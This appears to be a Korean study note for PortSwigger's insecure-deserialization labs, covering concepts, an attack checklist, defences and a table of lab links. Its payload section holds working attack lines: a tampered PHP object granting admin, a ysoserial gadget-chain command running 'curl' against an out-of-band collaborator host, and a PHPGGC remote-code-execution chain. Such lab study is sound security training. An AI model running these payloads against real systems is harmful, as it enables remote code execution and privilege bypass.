# 안전하지 않은 역직렬화

- 원문 주제: Insecure deserialization
- 공식 랩 목록: [LABS.md](../../LABS.md#deserialization)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

신뢰할 수 없는 **직렬화 데이터를 역직렬화**할 때, 객체의 속성이 조작되거나(권한 상승 등) 역직렬화 과정에서 **가젯 체인**이 실행돼 RCE로 이어지는 취약점.

- 속성 조작: `admin=false`를 `true`로 바꾸는 식의 로직 우회
- 가젯 체인: 애플리케이션/라이브러리에 이미 존재하는 클래스들의 매직 메서드를 엮어 임의 코드 실행 (PHP `__wakeup`/`__destruct`, Java `readObject` 등)

## 공격 흐름 / 체크리스트

1. 직렬화 데이터를 찾는다(PHP `O:` 문자열, Java `rO0`/`AC ED`, Ruby, Base64 등).
2. 먼저 속성 조작으로 로직을 우회할 수 있는지 본다.
3. 타입 혼동(예: 문자열↔정수)으로 비교 로직을 깬다.
4. RCE가 목표면 알려진 가젯 체인을 쓴다(ysoserial 등) 또는 소스를 보고 커스텀 체인을 만든다.
5. PHP면 PHAR 역직렬화(파일 작업 함수 트리거)도 고려한다.

## 자주 쓰는 페이로드

```text
# PHP 직렬화 객체 속성 조작
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}

# 타입 혼동 (느슨한 비교 ==)
s:5:"token";i:0;      (정수 0이 많은 문자열과 == true)

# Java 가젯 체인 (ysoserial)
java -jar ysoserial.jar CommonsCollections4 'curl COLLABORATOR' | base64

# PHP 사전 제작 체인 (PHPGGC)
phpggc Symfony/RCE4 system id -b
```

## 방어 방법

- 신뢰할 수 없는 데이터를 **역직렬화하지 않는다**. 꼭 필요하면 서명/무결성 검증을 둔다.
- JSON 등 데이터 전용 포맷을 쓰고, 객체를 코드로 복원하지 않는다.
- 역직렬화 허용 클래스를 화이트리스트로 제한한다.
- 취약한 라이브러리 버전을 패치한다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [직렬화된 객체 수정하기](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-objects) |[풀이](01-deserialization-modifying-serialized-objects.md) |
| ⬜ | 🟡 중급 | [직렬화된 데이터 타입 수정하기](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-data-types) |[풀이](02-deserialization-modifying-serialized-data-types.md) |
| ⬜ | 🟡 중급 | [애플리케이션 기능을 이용한 안전하지 않은 역직렬화 공격](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-application-functionality-to-exploit-insecure-deserialization) |[풀이](03-deserialization-using-application-functionality-to-exploit-i.md) |
| ⬜ | 🟡 중급 | [PHP의 임의 객체 인젝션](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-arbitrary-object-injection-in-php) |[풀이](04-deserialization-arbitrary-object-injection-in-php.md) |
| ⬜ | 🟡 중급 | [Apache Commons를 이용한 Java 역직렬화 공격](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-java-deserialization-with-apache-commons) |[풀이](05-deserialization-exploiting-java-deserialization-with-apache-.md) |
| ⬜ | 🟡 중급 | [미리 만들어진 가젯 체인을 이용한 PHP 역직렬화 공격](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-php-deserialization-with-a-pre-built-gadget-chain) |[풀이](06-deserialization-exploiting-php-deserialization-with-a-pre-bu.md) |
| ⬜ | 🟡 중급 | [공개된 가젯 체인을 이용한 Ruby 역직렬화 공격](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-ruby-deserialization-using-a-documented-gadget-chain) |[풀이](07-deserialization-exploiting-ruby-deserialization-using-a-docu.md) |
| ⬜ | 🔴 고급 | [Java 역직렬화용 커스텀 가젯 체인 만들기](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-developing-a-custom-gadget-chain-for-java-deserialization) |[풀이](08-deserialization-developing-a-custom-gadget-chain-for-java-de.md) |
| ⬜ | 🔴 고급 | [PHP 역직렬화용 커스텀 가젯 체인 만들기](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-developing-a-custom-gadget-chain-for-php-deserialization) |[풀이](09-deserialization-developing-a-custom-gadget-chain-for-php-des.md) |
| ⬜ | 🔴 고급 | [PHAR 역직렬화로 커스텀 가젯 체인 실행하기](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-phar-deserialization-to-deploy-a-custom-gadget-chain) |[풀이](10-deserialization-using-phar-deserialization-to-deploy-a-custo.md) |

## 참고

- [PortSwigger — Insecure deserialization](https://portswigger.net/web-security/deserialization)
- [OWASP — Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
